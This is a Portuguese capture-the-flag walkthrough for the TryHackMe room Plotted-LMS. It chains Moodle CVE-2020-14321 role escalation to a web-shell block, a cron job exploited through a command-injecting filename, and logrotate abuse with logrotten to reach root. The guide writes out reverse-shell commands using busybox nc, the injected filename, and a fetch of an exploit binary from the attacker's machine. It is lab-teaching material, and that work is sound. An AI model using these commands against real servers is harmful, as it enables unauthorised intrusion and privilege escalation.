# Plotted-LMS

- Sala: [Plotted-LMS](https://tryhackme.com/room/plottedlms)
- Tipo: Challenge · Dificuldade: Hard
- Técnicas: enumeração HTTP, elevação de papel no Moodle (CVE-2020-14321), injeção de comando em tarefa cron e abuso de `logrotate`.

## Estado da Lab Machine

O percurso abaixo descreve a exploração de uma instância **com o Moodle funcional**. Em quatro Lab Machines iniciadas em 27/12/2026, as portas 9020 e 8820 devolveram arquivos PHP como texto, sem executá-los. As duas respostas foram aceitas pelo TryHackMe, mas a cadeia de exploração não pôde ser repetida nessas instâncias. Antes de avançar, confirme que `/moodle/index.php` renderiza a página de login. Se a resposta começar literalmente por `<?php`, o cadastro e a vulnerabilidade do Moodle não funcionarão nessa imagem; reiniciar a VM quatro vezes não corrigiu o serviço.

## Preparação

Inicie somente a **Lab Machine** e use sua Kali conectada à VPN. Aguarde até cinco minutos, copie o IP da sala e confira os serviços e o Moodle:

```bash
export IP='<IP_DA_LAB>'
nmap -Pn -sV -p 22,80,873,8820,9020 "$IP"
curl -sS -D /tmp/plotted-moodle-headers \
  -o /tmp/plotted-moodle-body "http://$IP:9020/moodle/index.php"
head -c 160 /tmp/plotted-moodle-body
```

Na imagem funcional, o ponto de entrada é o Moodle em `:9020/moodle/`. As páginas da porta 873 (Rail) exibem uma SQLi no parâmetro `sid`, mas os testes nesta sessão só alcançaram o banco `orrs`, sem privilégio `FILE` nem acesso ao banco do Moodle.

## Tarefa 1, pergunta 1 - What is the user.txt flag?

Abra `http://<IP_DA_LAB>:9020/moodle/`, crie uma conta com o domínio de e-mail aceito pela página de cadastro e inscreva-a no curso **Teachers Only**. Confirme que a conta recebeu o papel de professor. Copie o valor do cookie `MoodleSession` dessa sessão.

A [CVE-2020-14321](https://moodle.org/mod/forum/discuss.php?d=407393) permite que um professor atribua a si mesmo o papel de gerente no curso pelo endpoint de matrículas. Com esse papel, o [PoC do pesquisador](https://github.com/HoangKien1020/CVE-2020-14321) instala um bloco com um ponto de execução de comandos. Revise o código antes de usá-lo e substitua os valores da sua instância:

```bash
git clone https://github.com/HoangKien1020/CVE-2020-14321.git
cd CVE-2020-14321
python3 -m venv .venv
. .venv/bin/activate
python -m pip install requests
python cve202014321.py \
  -url "http://$IP:9020/moodle" \
  -cookie '<VALOR_DO_MOODLESESSION>' -cmd id
```

Confirme `id` como usuário do servidor web na saída. O PoC informa o endereço do bloco instalado; use esse endereço para obter uma shell no laboratório. Por exemplo, com um listener na Kali:

```bash
nc -lvnp 4444
```

Em outro terminal, acione o comando pelo bloco, substituindo o IP da **sua Kali na VPN**:

```bash
export RCE="http://$IP:9020/moodle/blocks/rce/lang/en/block_rce.php"
export KALI_IP='<IP_DA_KALI_NA_VPN>'
curl -G --data-urlencode "cmd=busybox nc $KALI_IP 4444 -e /bin/bash" "$RCE"
```

Na shell recebida, leia `/etc/crontab` e `/home/plot_admin/backup.py`. O cron de `plot_admin` copia arquivos de `/var/www/uploadedfiles/filedir/` por meio de `os.system`, incluindo o nome de cada arquivo em uma linha de shell. Um nome que contenha substituição de comando executa como `plot_admin` quando a tarefa percorrer a pasta. Abra outro listener e crie **no diretório gravável do alvo** um arquivo com um nome semelhante a este, ajustando IP e porta:

```bash
nc -lvnp 4445
```

```bash
cd /var/www/uploadedfiles/filedir
KALI_IP='<IP_DA_KALI_NA_VPN>'
touch -- "\$(busybox nc $KALI_IP 4445 -e /bin/bash)"
```

Espere a execução do cron e confirme `id` na nova shell. Leia `/home/plot_admin/user.txt` e envie seu conteúdo na primeira pergunta.

Resposta: `7e0...`

## Tarefa 1, pergunta 2 - What is the root.txt flag?

Ainda como `plot_admin`, examine `/etc/logbackup.cfg`, a versão de `logrotate` e os arquivos de log copiados para `/home/plot_admin/.logs_backup/`. A imagem funcional executa uma versão vulnerável de `logrotate` como root em uma tarefa periódica. Identifique o arquivo efetivamente rotacionado com `pspy` ou pela configuração; não use um caminho presumido.

O [logrotten](https://github.com/whotwagner/logrotten) explora a troca do arquivo de log por um link simbólico no instante da rotação. Compile o utilitário na Kali e transfira o binário para um diretório gravável na VM:

```bash
git clone https://github.com/whotwagner/logrotten.git
cd logrotten
gcc -static -o logrotten logrotten.c
```

Sirva o binário pela Kali (`python3 -m http.server 8000` no diretório que contém `logrotten`) e transfira-o para `/tmp` no alvo. Prepare no alvo um `payload.sh` que copie `/root/root.txt` para um arquivo temporário legível e execute o utilitário sobre o log encontrado. Ajuste o caminho do log conforme `/etc/logbackup.cfg` e a saída do `find`:

```bash
curl -fsS "http://<IP_DA_KALI_NA_VPN>:8000/logrotten" -o /tmp/logrotten
chmod +x /tmp/logrotten
cd /tmp
printf '#!/bin/sh\ncp /root/root.txt /tmp/plotted-root-flag\nchmod 644 /tmp/plotted-root-flag\n' > payload.sh
chmod +x payload.sh
find /home/plot_admin/.logs_backup -type f
./logrotten -p payload.sh '<ARQUIVO_DE_LOG_ROTACIONADO>'
```

Após a rotação, leia `/tmp/plotted-root-flag` e envie seu conteúdo na segunda pergunta. Remova os arquivos criados e encerre a Lab Machine.

Resposta: `26d...`

## Arquivos auxiliares

Nenhum arquivo próprio deste guia. Os links acima levam aos projetos de pesquisa usados no percurso de referência. A execução completa depende de uma instância que processe PHP no Moodle.

## Referências técnicas

- [Aviso da CVE-2020-14321 no Moodle](https://moodle.org/mod/forum/discuss.php?d=407393).
- [PoC de elevação de professor a gerente](https://github.com/HoangKien1020/CVE-2020-14321).
- [Relato técnico da cadeia Moodle, cron e logrotate](https://github.com/AleHelp/Writeups-Tryhackme/blob/main/Plotted-LMS/Plotted-LMS.md).
